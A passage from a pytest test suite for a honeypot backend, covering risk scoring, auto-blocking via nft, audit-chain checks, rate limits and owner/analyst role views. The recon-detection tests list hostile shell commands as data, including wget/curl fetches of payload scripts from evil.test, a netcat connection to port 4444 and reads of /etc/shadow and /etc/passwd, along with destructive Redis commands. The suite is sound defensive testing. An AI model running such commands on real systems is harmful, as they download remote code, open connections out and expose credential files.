        api_client, username="analyst", password="hmg-analyst-2026"
    )

    # Owner must supply PIN to disable auto_block (403, not 401)
    no_pin = api_client.post(
        "/api/protection",
        headers=owner_headers,
        json={"auto_block": False},
    )
    assert no_pin.status_code == 403

    owner_off = api_client.post(
        "/api/protection",
        headers=owner_headers,
        json={"auto_block": False, "pin": "1234"},
    )
    assert owner_off.status_code == 200
    assert owner_off.json()["auto_block"] is False

    # Analyst toggles directly without PIN via /api/protection
    analyst_on = api_client.post(
        "/api/protection",
        headers=analyst_headers,
        json={"auto_block": True},
    )
    assert analyst_on.status_code == 200
    assert analyst_on.json()["auto_block"] is True

    # Analyst delegate /api/settings/auto-block also logs analyst actor
    analyst_off = api_client.post(
        "/api/settings/auto-block",
        headers=analyst_headers,
        json={"auto_block_enabled": False},
    )
    assert analyst_off.status_code == 200
    assert analyst_off.json()["auto_block"] is False

    audit_rows = api_client.get("/api/audit", headers=analyst_headers).json()
    prot_actors = [
        r["actor"] for r in audit_rows if r["action"] == "protection_updated"
    ]
    assert prot_actors == [
        "analyst:analyst",
        "analyst:analyst",
        "owner:clinic-staff",
    ]
    assert verify_audit_chain()["valid"] is True


def test_nft_failure_during_auto_block_manual_block_and_get_enforced_ips(
    api_client: TestClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from backend import engine as engine_module

    owner_headers = _login_headers(api_client, pin="1234")
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )

    def _raise_nft_error(*args: Any, **kwargs: Any) -> Any:
        raise subprocess.CalledProcessError(
            1, ["sudo", "-n", "nft"], stderr="permission denied"
        )

    # 1. get_enforced_ips() must return None on kernel query failure (not empty set)
    monkeypatch.setattr(engine_module, "get_active_rules", _raise_nft_error)
    assert engine_module.get_enforced_ips() is None

    # 2. Auto-block failure must NOT return 500 or drop the incident score
    monkeypatch.setattr(engine_module, "quarantine_ip", _raise_nft_error)
    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 54001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "root", "session_id": "nft-fail-1"},
            "timestamp": "2026-12-24T09:00:00Z",
        },
    )
    high_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 54001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_command",
            "details": {
                "username": "root",
                "command": "cat /etc/passwd",
                "session_id": "nft-fail-1",
            },
            "timestamp": "2026-12-24T09:00:10Z",
        },
    )
    assert high_resp.status_code == 201
    inc = high_resp.json()["incident"]
    assert inc["risk_score"] == 80
    assert inc["status"] == "pending_approval"
    assert inc["enforced"] is None
    assert "Blocking failed" in inc["owner_summary"]
    assert inc.get("blocking_failed") is True

    audit_rows = api_client.get("/api/audit", headers=analyst_headers).json()
    assert any(r["action"] == "auto_quarantine_failed" for r in audit_rows)

    # 3. Manual block & release catch nft errors gracefully (503, not 500)
    monkeypatch.setattr(main_module, "quarantine_ip", _raise_nft_error)
    monkeypatch.setattr(main_module, "release_ip", _raise_nft_error)
    manual_block = api_client.post("/api/quarantine/10.10.10.10", headers=owner_headers)
    assert manual_block.status_code == 503
    assert "Blocking failed" in manual_block.json()["detail"]

    manual_rel = api_client.post("/api/release/10.10.10.10", headers=owner_headers)
    assert manual_rel.status_code == 503
    assert "Release failed" in manual_rel.json()["detail"]

    assert verify_audit_chain()["valid"] is True


def test_reblock_after_manual_block_expiry_on_new_high_risk_attack(
    api_client: TestClient,
) -> None:
    owner_headers = _login_headers(api_client, pin="1234")

    # Manually block 10.10.10.10
    q_resp = api_client.post("/api/quarantine/10.10.10.10", headers=owner_headers)
    assert q_resp.status_code == 200
    assert q_resp.json()["incident"]["status"] == "quarantined"
    assert q_resp.json()["incident"]["enforced"] is True

    # Simulate 1h kernel TTL expiry with no new activity: must NOT auto re-block
    reset_dry_run_rules()
    assert get_active_rules() == []
    check = api_client.get(
        f"/api/incidents/{q_resp.json()['incident']['id']}", headers=owner_headers
    ).json()
    assert check["status"] == "quarantined"
    assert check["enforced"] is False
    assert get_active_rules() == []

    # New high-risk attack with auto-block ON MUST re-block the expired host
    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 55001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "root", "session_id": "reblock-1"},
            "timestamp": "2026-12-24T10:00:00Z",
        },
    )
    attack = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 55001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_command",
            "details": {
                "username": "root",
                "command": "cat /etc/passwd",
                "session_id": "reblock-1",
            },
            "timestamp": "2026-12-24T10:00:15Z",
        },
    )
    assert attack.status_code == 201
    assert attack.json()["incident"]["enforced"] is True
    assert any(r["ip"] == "10.10.10.10" for r in get_active_rules())


def test_dismiss_rejects_409_while_enforced_and_succeeds_after_release(
    api_client: TestClient,
) -> None:
    owner_headers = _login_headers(api_client, pin="1234")

    # High-risk attack -> auto_quarantined & enforced
    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 56001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "root", "session_id": "dsm-1"},
            "timestamp": "2026-12-24T11:00:00Z",
        },
    )
    attack = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 56001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_command",
            "details": {
                "username": "root",
                "command": "cat /etc/passwd",
                "session_id": "dsm-1",
            },
            "timestamp": "2026-12-24T11:00:10Z",
        },
    )
    inc_id = attack.json()["incident"]["id"]
    assert attack.json()["incident"]["enforced"] is True

    # Dismiss MUST be rejected with 409 while kernel block is active
    blocked_dismiss = api_client.post(
        f"/api/incidents/{inc_id}/dismiss", headers=owner_headers
    )
    assert blocked_dismiss.status_code == 409
    assert "Unblock device before dismissing" in blocked_dismiss.json()["detail"]

    # After release, dismiss MUST succeed with 200
    rel = api_client.post("/api/release/10.10.10.10", headers=owner_headers)
    assert rel.status_code == 200
    ok_dismiss = api_client.post(
        f"/api/incidents/{inc_id}/dismiss", headers=owner_headers
    )
    assert ok_dismiss.status_code == 200
    assert ok_dismiss.json()["status"] == "dismissed"


def test_incident_list_omits_replay_steps_and_burst_is_capped(
    api_client: TestClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from backend import engine as engine_module

    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )
    engine_module.reset_ingest_rate_limiter()
    monkeypatch.setattr(engine_module, "INGEST_RATE_LIMIT_PER_SOURCE", 5)

    statuses: list[int] = []
    for i in range(10):
        resp = api_client.post(
            "/api/events",
            headers=INGEST_HEADERS,
            json={
                "source_ip": "10.10.10.33",
                "source_port": 57000 + i,
                "target_ip": "10.10.10.1",
                "target_port": 8088,
                "honeypot_service": "http_decoy",
                "event_type": "http_probe",
                "details": {"method": "GET", "path": "/"},
            },
        )
        statuses.append(resp.status_code)

    assert statuses.count(201) == 5
    assert statuses.count(429) == 5
    assert engine_module.get_dropped_events_count() == 5

    inc_list = api_client.get("/api/incidents", headers=analyst_headers).json()
    assert len(inc_list) >= 1
    assert "replay_steps" not in inc_list[0]

    inc_detail = api_client.get(
        f"/api/incidents/{inc_list[0]['id']}", headers=analyst_headers
    ).json()
    assert "replay_steps" in inc_detail
    assert isinstance(inc_detail["replay_steps"], list)


def test_health_endpoint_caches_audit_verification(
    api_client: TestClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = 0
    real_verify = main_module.verify_audit_chain

    def _counting_verify(*args: Any, **kwargs: Any) -> dict[str, Any]:
        nonlocal calls
        calls += 1
        return real_verify(*args, **kwargs)

    monkeypatch.setattr(main_module, "verify_audit_chain", _counting_verify)
    main_module.reset_health_audit_cache()

    for _ in range(5):
        resp = api_client.get("/api/health")
        assert resp.status_code == 200
        assert resp.json()["audit_valid"] is True

    # Must verify once and serve subsequent /api/health calls from cache
    assert calls == 1


def test_correlation_window_uses_most_recent_events_not_oldest(
    api_client: TestClient,
) -> None:
    """100 noise events in the window must not hide newer high-risk SSH attacks."""
    from backend.db import get_connection

    conn = get_connection()
    try:
        with conn:
            for i in range(100):
                mm = 56 + (i // 60)
                ss = i % 60
                conn.execute(
                    """
                    INSERT INTO events (
                        timestamp, source_ip, source_port, target_ip, target_port,
                        protocol, honeypot_service, event_type, severity,
                        details_json, incident_id
                    )
                    VALUES (?, '10.10.10.10', ?, '10.10.10.1', 8088, 'tcp',
                            'http_decoy', 'http_probe', 'low', '{"method":"GET","path":"/"}', NULL)
                    """,
                    (f"2026-12-24T11:{mm:02d}:{ss:02d}Z", 40000 + i),
                )
    finally:
        conn.close()

    login_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 59001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "root", "session_id": "win-bypass"},
            "timestamp": "2026-12-24T11:59:00Z",
        },
    )
    assert login_resp.status_code == 201

    cmd_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 59001,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_command",
            "details": {
                "username": "root",
                "command": "cat /etc/passwd",
                "session_id": "win-bypass",
            },
            "timestamp": "2026-12-24T11:59:10Z",
        },
    )
    assert cmd_resp.status_code == 201
    body = cmd_resp.json()
    assert body["risk_tier"] == "high"
    assert body["risk_score"] >= 70
    assert body["incident"]["status"] == "auto_quarantined"
    assert body["incident"]["enforced"] is True


def test_concurrent_process_event_serializes_per_ip_without_duplicates_or_downgrade(
    api_client: TestClient,
) -> None:
    from concurrent.futures import ThreadPoolExecutor

    from backend.containment import quarantine_ip
    from backend.db import get_connection
    from backend.engine import process_event
    from backend.models import HoneypotEventIn

    # B1/B5: concurrent events for the same IP must produce exactly 1 open incident
    events = [
        HoneypotEventIn(
            source_ip="10.10.10.55",
            source_port=51000 + i,
            target_ip="10.10.10.1",
            target_port=8088,
            honeypot_service="http_decoy",
            event_type="http_sensitive_probe",
            details={"method": "GET", "path": "/admin"},
            timestamp=f"2026-12-27T09:00:{i:02d}Z",
        )
        for i in range(8)
    ]
    with ThreadPoolExecutor(max_workers=8) as pool:
        results = list(pool.map(process_event, events))

    inc_ids = {r["incident"]["id"] for r in results}
    assert len(inc_ids) == 1

    conn = get_connection()
    try:
        open_count = conn.execute(
            """
            SELECT COUNT(*) FROM incidents
            WHERE source_ip = '10.10.10.55'
              AND status IN ('pending_approval', 'auto_quarantined', 'quarantined')
            """
        ).fetchone()[0]
        assert open_count == 1
    finally:
        conn.close()

    # Actively enforced block must NEVER downgrade to pending_approval on a follow-up low-risk event
    quarantine_ip("10.10.10.56", reason="pre-enforced test block")
    low_event = HoneypotEventIn(
        source_ip="10.10.10.56",
        source_port=51100,
        target_ip="10.10.10.1",
        target_port=8088,
        honeypot_service="http_decoy",
        event_type="http_probe",
        details={"method": "GET", "path": "/"},
        timestamp="2026-12-27T09:01:00Z",
    )
    follow_up = process_event(low_event)
    assert follow_up["incident"]["status"] == "auto_quarantined"
    assert follow_up["incident"]["enforced"] is True


def test_rate_limit_buckets_by_service_and_event_type(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from backend import engine as engine_module

    engine_module.reset_ingest_rate_limiter()
    monkeypatch.setattr(engine_module, "INGEST_RATE_LIMIT_PER_SOURCE", 3)

    # Flood Redis PING probes until capped
    assert engine_module.check_ingest_rate_limit("10.10.10.10", "redis_decoy", "redis_probe") is True
    assert engine_module.check_ingest_rate_limit("10.10.10.10", "redis_decoy", "redis_probe") is True
    assert engine_module.check_ingest_rate_limit("10.10.10.10", "redis_decoy", "redis_probe") is True
    assert engine_module.check_ingest_rate_limit("10.10.10.10", "redis_decoy", "redis_probe") is False

    # Other services/event types for the same IP MUST remain allowed
    assert engine_module.check_ingest_rate_limit("10.10.10.10", "ssh_decoy", "ssh_login_attempt") is True
    assert engine_module.check_ingest_rate_limit("10.10.10.10", "smb_decoy", "smb_probe") is True
    assert engine_module.check_ingest_rate_limit("10.10.10.10", "http_decoy", "http_sensitive_probe") is True
    assert engine_module.get_dropped_events_count() == 1


def test_window_eviction_preserves_distinct_service_event_types(
    api_client: TestClient,
) -> None:
    from backend.db import get_connection
    from backend.engine import process_event
    from backend.models import HoneypotEventIn

    # Attack happens FIRST (SSH login + recon command)
    process_event(
        HoneypotEventIn(
            source_ip="10.10.10.77",
            source_port=52001,
            target_ip="10.10.10.1",
            target_port=2222,
            honeypot_service="ssh_decoy",
            event_type="ssh_login_attempt",
            details={"username": "root", "session_id": "evict-1"},
            timestamp="2026-12-27T09:00:00Z",
        )
    )
    process_event(
        HoneypotEventIn(
            source_ip="10.10.10.77",
            source_port=52001,
            target_ip="10.10.10.1",
            target_port=2222,
            honeypot_service="ssh_decoy",
            event_type="ssh_command",
            details={"username": "root", "command": "cat /etc/passwd", "session_id": "evict-1"},
            timestamp="2026-12-27T09:00:05Z",
        )
    )

    # Followed by 120 newer low-risk Redis PINGs inside the same 5-minute window
    conn = get_connection()
    try:
        with conn:
            for i in range(120):
                mm = 1 + (i // 60)
                ss = i % 60
                conn.execute(
                    """
                    INSERT INTO events (
                        timestamp, source_ip, source_port, target_ip, target_port,
                        protocol, honeypot_service, event_type, severity,
                        details_json, incident_id
                    )
                    VALUES (?, '10.10.10.77', ?, '10.10.10.1', 6379, 'tcp',
                            'redis_decoy', 'redis_probe', 'low',
                            '{"command":"PING","arg_count":0}', NULL)
                    """,
                    (f"2026-12-27T09:{mm:02d}:{ss:02d}Z", 41000 + i),
                )
    finally:
        conn.close()

    last_res = process_event(
        HoneypotEventIn(
            source_ip="10.10.10.77",
            source_port=41999,
            target_ip="10.10.10.1",
            target_port=6379,
            honeypot_service="redis_decoy",
            event_type="redis_probe",
            details={"command": "PING", "arg_count": 0},
            timestamp="2026-12-27T09:03:00Z",
        )
    )
    rule_ids = {r["rule_id"] for r in last_res["risk_breakdown"]}
    assert "ssh_login_attempt" in rule_ids
    assert "ssh_post_login_recon" in rule_ids
    assert last_res["risk_tier"] == "high"
    assert last_res["incident"]["status"] == "auto_quarantined"


def test_smb_share_only_scoring_and_multi_protocol_bonus(
    api_client: TestClient,
) -> None:
    from backend.engine import evaluate_risk, process_event
    from backend.models import HoneypotEventIn

    # Bare SMB header (no shares) and empty shares list must score 0
    bare_score, bare_rules = evaluate_risk(
        [
            {
                "honeypot_service": "smb_decoy",
                "event_type": "smb_probe",
                "details": {"bytes_received": 64},
            }
        ]
    )
    assert bare_score == 0
    assert bare_rules == []

    empty_score, empty_rules = evaluate_risk(
        [
            {
                "honeypot_service": "smb_decoy",
                "event_type": "smb_probe",
                "details": {"shares": []},
            }
        ]
    )
    assert empty_score == 0
    assert empty_rules == []

    # Bare SMB header + /login must NOT auto-block (no smb_share_probe, no multi-protocol bonus)
    process_event(
        HoneypotEventIn(
            source_ip="10.10.10.81",
            source_port=53001,
            target_ip="10.10.10.1",
            target_port=4450,
            honeypot_service="smb_decoy",
            event_type="smb_probe",
            details={"bytes_received": 64},
            timestamp="2026-12-27T09:10:00Z",
        )
    )
    bare_combo = process_event(
        HoneypotEventIn(
            source_ip="10.10.10.81",
            source_port=53002,
            target_ip="10.10.10.1",
            target_port=8088,
            honeypot_service="http_decoy",
            event_type="http_sensitive_probe",
            details={"method": "GET", "path": "/login"},
            timestamp="2026-12-27T09:10:05Z",
        )
    )
    assert bare_combo["risk_score"] == 25
    assert bare_combo["risk_tier"] == "noise"
    assert bare_combo["incident"]["status"] == "pending_approval"
    assert bare_combo["incident"]["enforced"] is False

    # Actual share probe ("Billing") + /login MUST reach high (30+25+20=75) and auto-block
    process_event(
        HoneypotEventIn(
            source_ip="10.10.10.82",
            source_port=53011,
            target_ip="10.10.10.1",
            target_port=4450,
            honeypot_service="smb_decoy",
            event_type="smb_probe",
            details={"shares": ["Billing"]},
            timestamp="2026-12-27T09:10:00Z",
        )
    )
    share_combo = process_event(
        HoneypotEventIn(
            source_ip="10.10.10.82",
            source_port=53012,
            target_ip="10.10.10.1",
            target_port=8088,
            honeypot_service="http_decoy",
            event_type="http_sensitive_probe",
            details={"method": "GET", "path": "/login"},
            timestamp="2026-12-27T09:10:05Z",
        )
    )
    assert share_combo["risk_score"] == 75
    assert share_combo["risk_tier"] == "high"
    assert share_combo["incident"]["status"] == "auto_quarantined"
    assert share_combo["incident"]["enforced"] is True


def test_ssh_recon_parsing_splits_separators_and_checks_basename() -> None:
    from backend.engine import _is_ssh_recon_command, _ssh_command_mitre

    for cmd in (
        "/usr/bin/wget http://evil.test/payload.sh",
        "ls; cat /etc/shadow",
        "cd /tmp && curl http://evil.test/a.sh",
        "nc 10.10.20.50 4444",
        "ssh root@10.10.20.50",
        "id",
        "ls || id",
        "echo ok | /usr/bin/curl -s http://evil.test",
        "FOO=1 /bin/cat /etc/passwd",
        "/sbin/ip a",
        "ps aux",
    ):
        assert _is_ssh_recon_command(cmd) is True, f"Expected recon match for: {cmd!r}"

    for benign in ("ls -la", "pwd", "exit", "echo hello", "cat README.md", ""):
        assert _is_ssh_recon_command(benign) is False, f"Unexpected recon match for: {benign!r}"

    assert _ssh_command_mitre(["/usr/bin/wget http://evil.test/p"])[0] == "T1105"
    assert _ssh_command_mitre(["cd /tmp && curl http://evil.test/p"])[0] == "T1105"
    assert _ssh_command_mitre(["ls; cat /etc/shadow"])[0] == "T1087"
    assert _ssh_command_mitre(["id"])[0] == "T1059"


def test_redis_destructive_verbs_high_risk_and_no_http_volume_autoblock(
    api_client: TestClient,
) -> None:
    from backend.engine import evaluate_risk, process_event
    from backend.models import HoneypotEventIn

    for idx, details in enumerate(
        (
            {"command": "CONFIG SET", "arg_count": 2},
            {"command": "CONFIG", "subcommand": "SET", "arg_count": 2},
            {"command": "SLAVEOF", "arg_count": 2},
            {"command": "REPLICAOF", "arg_count": 2},
            {"command": "FLUSHALL", "arg_count": 0},
            {"command": "FLUSHDB", "arg_count": 0},
        )
    ):
        ip = f"10.10.10.{90 + idx}"
        res = process_event(
            HoneypotEventIn(
                source_ip=ip,
                source_port=54000 + idx,
                target_ip="10.10.10.1",
                target_port=6379,
                honeypot_service="redis_decoy",
                event_type="redis_probe",
                details=details,
                timestamp=f"2026-12-27T09:20:0{idx}Z",
            )
        )
        assert res["risk_score"] == 70, f"Unexpected score for {details}: {res['risk_score']}"
        assert res["risk_tier"] == "high"
        assert res["incident"]["status"] == "auto_quarantined"
        assert any(
            r["rule_id"] == "redis_destructive_command" for r in res["risk_breakdown"]
        )

    # CONFIG GET / INFO remain low-risk
    for benign_cmd in ("CONFIG GET", "CONFIG", "INFO", "PING"):
        score, rules = evaluate_risk(
            [
                {
                    "honeypot_service": "redis_decoy",
                    "event_type": "redis_probe",
                    "details": {"command": benign_cmd, "arg_count": 0},
                }
            ]
        )
        assert score == 25
        assert all(r["rule_id"] != "redis_destructive_command" for r in rules)

    # HTTP volume without sensitive paths must NOT auto-block
    http_res = None
    for i in range(10):
        http_res = process_event(
            HoneypotEventIn(
                source_ip="10.10.10.99",
                source_port=55000 + i,
                target_ip="10.10.10.1",
                target_port=8088,
                honeypot_service="http_decoy",
                event_type="http_probe",
                details={"method": "GET", "path": "/"},
                timestamp=f"2026-12-27T09:25:0{i}Z",
            )
        )
    assert http_res is not None
    assert http_res["risk_score"] == 20
    assert http_res["risk_tier"] == "noise"
    assert http_res["incident"]["status"] == "pending_approval"
    assert http_res["incident"]["enforced"] is False


def test_events_endpoint_wires_per_bucket_rate_limit(
    api_client: TestClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from backend import engine as engine_module

    engine_module.reset_ingest_rate_limiter()
    monkeypatch.setattr(engine_module, "INGEST_RATE_LIMIT_PER_SOURCE", 2)

    for i in range(2):
        r = api_client.post(
            "/api/events",
            headers=INGEST_HEADERS,
            json={
                "source_ip": "10.10.10.66",
                "source_port": 56000 + i,
                "target_ip": "10.10.10.1",
                "target_port": 6379,
                "honeypot_service": "redis_decoy",
                "event_type": "redis_probe",
                "details": {"command": "PING", "arg_count": 0},
            },
        )
        assert r.status_code == 201

    capped = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.66",
            "source_port": 56002,
            "target_ip": "10.10.10.1",
            "target_port": 6379,
            "honeypot_service": "redis_decoy",
            "event_type": "redis_probe",
            "details": {"command": "PING", "arg_count": 0},
        },
    )
    assert capped.status_code == 429

    # Different (service, event_type) for the SAME IP must still pass
    ssh_resp = api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.66",
            "source_port": 56010,
            "target_ip": "10.10.10.1",
            "target_port": 2222,
            "honeypot_service": "ssh_decoy",
            "event_type": "ssh_login_attempt",
            "details": {"username": "root", "session_id": "rl-ok"},
        },
    )
    assert ssh_resp.status_code == 201


def test_owner_isolation_rest_and_ws_and_untrusted_origin_rejected(
    api_client: TestClient,
) -> None:
    stripped_keys = {
        "risk_breakdown",
        "risk_score",
        "risk_tier",
        "severity",
        "mitre_tags",
        "iocs",
        "replay_steps",
    }
    owner_headers = _login_headers(api_client, pin="1234")
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )

    # Emit HTTP + SMB connect_only + Redis destructive command
    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 57100,
            "target_ip": "10.10.10.1",
            "target_port": 8088,
            "honeypot_service": "http_decoy",
            "event_type": "http_sensitive_probe",
            "details": {"method": "GET", "path": "/admin"},
            "timestamp": "2026-12-27T09:30:00Z",
        },
    )
    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 57101,
            "target_ip": "10.10.10.1",
            "target_port": 4450,
            "honeypot_service": "smb_decoy",
            "event_type": "connect_only",
            "details": {"bytes_received": 0, "shares": []},
            "timestamp": "2026-12-27T09:30:05Z",
        },
    )
    api_client.post(
        "/api/events",
        headers=INGEST_HEADERS,
        json={
            "source_ip": "10.10.10.10",
            "source_port": 57102,
            "target_ip": "10.10.10.1",
            "target_port": 6379,
            "honeypot_service": "redis_decoy",
            "event_type": "redis_probe",
            "details": {"command": "FLUSHALL", "arg_count": 0},
            "timestamp": "2026-12-27T09:30:10Z",
        },
    )

    # REST list & detail projection for owner
    owner_list = api_client.get("/api/incidents", headers=owner_headers).json()
    assert len(owner_list) == 1
    owner_inc = owner_list[0]
    assert stripped_keys.isdisjoint(owner_inc.keys())
    assert owner_inc["device_name"] == "Unknown Device (10.10.10.10)"
    assert owner_inc["protocols"] == ["HTTP", "REDIS"]  # excludes connect_only SMB
    assert "Probed Admin Login" in owner_inc["behavior_chips"]
    assert "Tried to Wipe or Reconfigure Database" in owner_inc["behavior_chips"]
    assert "Searched Shared Folders" not in owner_inc["behavior_chips"]

    inc_id = owner_inc["id"]
    owner_detail = api_client.get(
        f"/api/incidents/{inc_id}", headers=owner_headers
    ).json()
    assert stripped_keys.isdisjoint(owner_detail.keys())
    for ev in owner_detail["timeline"]:
        assert set(ev.keys()) == {"id", "timestamp", "honeypot_service", "event_type"}

    # Quarantine / release / dismiss responses also project for owner
    q_inc = api_client.post("/api/quarantine/10.10.10.10", headers=owner_headers).json()["incident"]
    assert stripped_keys.isdisjoint(q_inc.keys())
    rel_inc = api_client.post("/api/release/10.10.10.10", headers=owner_headers).json()["incidents"][0]
    assert stripped_keys.isdisjoint(rel_inc.keys())
    dis_inc = api_client.post(f"/api/incidents/{inc_id}/dismiss", headers=owner_headers).json()
    assert stripped_keys.isdisjoint(dis_inc.keys())

    # Untrusted WebSocket Origin must be rejected with 1008
    bad_ticket = api_client.post("/api/ws-ticket", headers=owner_headers).json()["ticket"]
    with pytest.raises(Exception):
        with api_client.websocket_connect(
            f"/ws?ticket={bad_ticket}",
            headers={"origin": "http://evil.example"},
        ):
            pass

    # Owner WS receives stripped payloads; Analyst WS receives full payloads
    owner_ticket = api_client.post("/api/ws-ticket", headers=owner_headers).json()["ticket"]
    analyst_ticket = api_client.post("/api/ws-ticket", headers=analyst_headers).json()["ticket"]
    with (
        api_client.websocket_connect(
            f"/ws?ticket={owner_ticket}",
            headers={"origin": "http://127.0.0.1:5173"},
        ) as owner_ws,
        api_client.websocket_connect(
            f"/ws?ticket={analyst_ticket}",
            headers={"origin": "http://127.0.0.1:5173"},
        ) as analyst_ws,
    ):
        api_client.post(
            "/api/events",
            headers=INGEST_HEADERS,
            json={
                "source_ip": "10.10.10.15",
                "source_port": 57200,
                "target_ip": "10.10.10.1",
                "target_port": 8088,
                "honeypot_service": "http_decoy",
                "event_type": "http_sensitive_probe",
                "details": {"method": "GET", "path": "/.env"},
                "timestamp": "2026-12-27T09:31:00Z",
            },
        )
        owner_ev_msg = owner_ws.receive_json()
        owner_inc_msg = owner_ws.receive_json()
        analyst_ev_msg = analyst_ws.receive_json()
        analyst_inc_msg = analyst_ws.receive_json()

        assert owner_ev_msg["type"] == "event_received"
        assert "risk_score" not in owner_ev_msg["data"]
        assert "risk_tier" not in owner_ev_msg["data"]
        assert owner_inc_msg["type"] == "incident_updated"
        assert stripped_keys.isdisjoint(owner_inc_msg["data"].keys())
        assert "protocols" in owner_inc_msg["data"]
        assert "behavior_chips" in owner_inc_msg["data"]

        assert analyst_ev_msg["data"]["risk_score"] == 25
        assert analyst_inc_msg["data"]["risk_score"] == 25
        assert "risk_breakdown" in analyst_inc_msg["data"]


def test_blocklist_export_only_includes_source_ips() -> None:
    from backend.exports import build_blocklist

    output = build_blocklist(
        {
            "id": 42,
            "source_ip": "10.10.10.10",
            "risk_score": 80,
            "risk_tier": "high",
            "iocs": {
                "ips": ["10.10.10.10", "10.10.10.20", "8.8.8.8"],
                "urls": ["http://evil.test/payload.sh"],
            },
        }
    )
    ipv4_section = output.split("# IPv4 Addresses", 1)[1].split("# URLs", 1)[0]
    assert "10.10.10.10" in ipv4_section
    assert "10.10.10.20" not in ipv4_section
    assert "8.8.8.8" not in ipv4_section


def test_login_audit_global_rate_limit_and_utf8_pin(
    api_client: TestClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # Non-ASCII PIN/password must return 401 (never 500)
    assert api_client.post("/api/auth/login", json={"pin": "é123"}).status_code == 401
    assert (
        api_client.post(
            "/api/auth/login", json={"username": "analyst", "password": "pässwörd"}
        ).status_code
        == 401
    )

    # Successful login + audit check (never stores raw PIN/password)
    analyst_headers = _login_headers(
        api_client, username="analyst", password="hmg-analyst-2026"
    )
    audit = api_client.get("/api/audit", headers=analyst_headers).json()
    actions = [r["action"] for r in audit]
    assert "login_failed" in actions
    assert "login_succeeded" in actions
    assert "é123" not in str(audit)
    assert "pässwörd" not in str(audit)
    assert "hmg-analyst-2026" not in str(audit)

    # Global failed-login rate limit applies to non-loopback requests, exempts loopback
    main_module.reset_login_rate_limiter()
    monkeypatch.setattr(main_module, "GLOBAL_LOGIN_RATE_LIMIT_MAX_FAILURES", 3)
    for _ in range(3):
        resp = api_client.post("/api/auth/login", json={"pin": "9999"})
        assert resp.status_code == 401

    # Next request from non-loopback testclient hits global 429
    assert api_client.post("/api/auth/login", json={"pin": "1234"}).status_code == 429

    # Loopback request (127.0.0.1) is exempt from the global lock-out
    from starlette.requests import Request as StarletteRequest

    loopback_req = StarletteRequest(
        {
            "type": "http",
            "method": "POST",
            "path": "/api/auth/login",
            "headers": [],
            "client": ("127.0.0.1", 40000),
        }
    )
    res = asyncio.run(main_module.login(main_module.LoginRequest(pin="1234"), loopback_req))
    assert res["role"] == "owner"


def test_concurrent_process_event_and_manual_quarantine_no_integrity_error(
    api_client: TestClient,
) -> None:
    import threading
    from concurrent.futures import ThreadPoolExecutor

    from backend.auth import AuthUser
    from backend.containment import reset_dry_run_rules
    from backend.db import get_connection
    from backend.engine import process_event
    from backend.models import HoneypotEventIn

    owner_user = AuthUser(actor="owner:clinic-staff", role="owner")

    # Repeat across multiple brand-new IPs to force overlap between both handlers
    for idx in range(10):
        target_ip = f"10.10.10.{210 + idx}"
        reset_dry_run_rules()
        barrier = threading.Barrier(2)

        def _run_event(ip: str = target_ip, bar: threading.Barrier = barrier) -> dict[str, Any]:
            ev = HoneypotEventIn(
                source_ip=ip,
                source_port=58000,
                target_ip="10.10.10.1",
                target_port=8088,
                honeypot_service="http_decoy",
                event_type="http_sensitive_probe",
                details={"method": "GET", "path": "/admin"},
                timestamp="2026-12-27T09:50:00Z",
            )
            bar.wait()
            return process_event(ev)

        def _run_manual(ip: str = target_ip, bar: threading.Barrier = barrier) -> dict[str, Any]:
            bar.wait()
            return asyncio.run(main_module.manual_quarantine(ip, user=owner_user))

        with ThreadPoolExecutor(max_workers=2) as pool:
            f1 = pool.submit(_run_event)
            f2 = pool.submit(_run_manual)
            r1 = f1.result()
            r2 = f2.result()

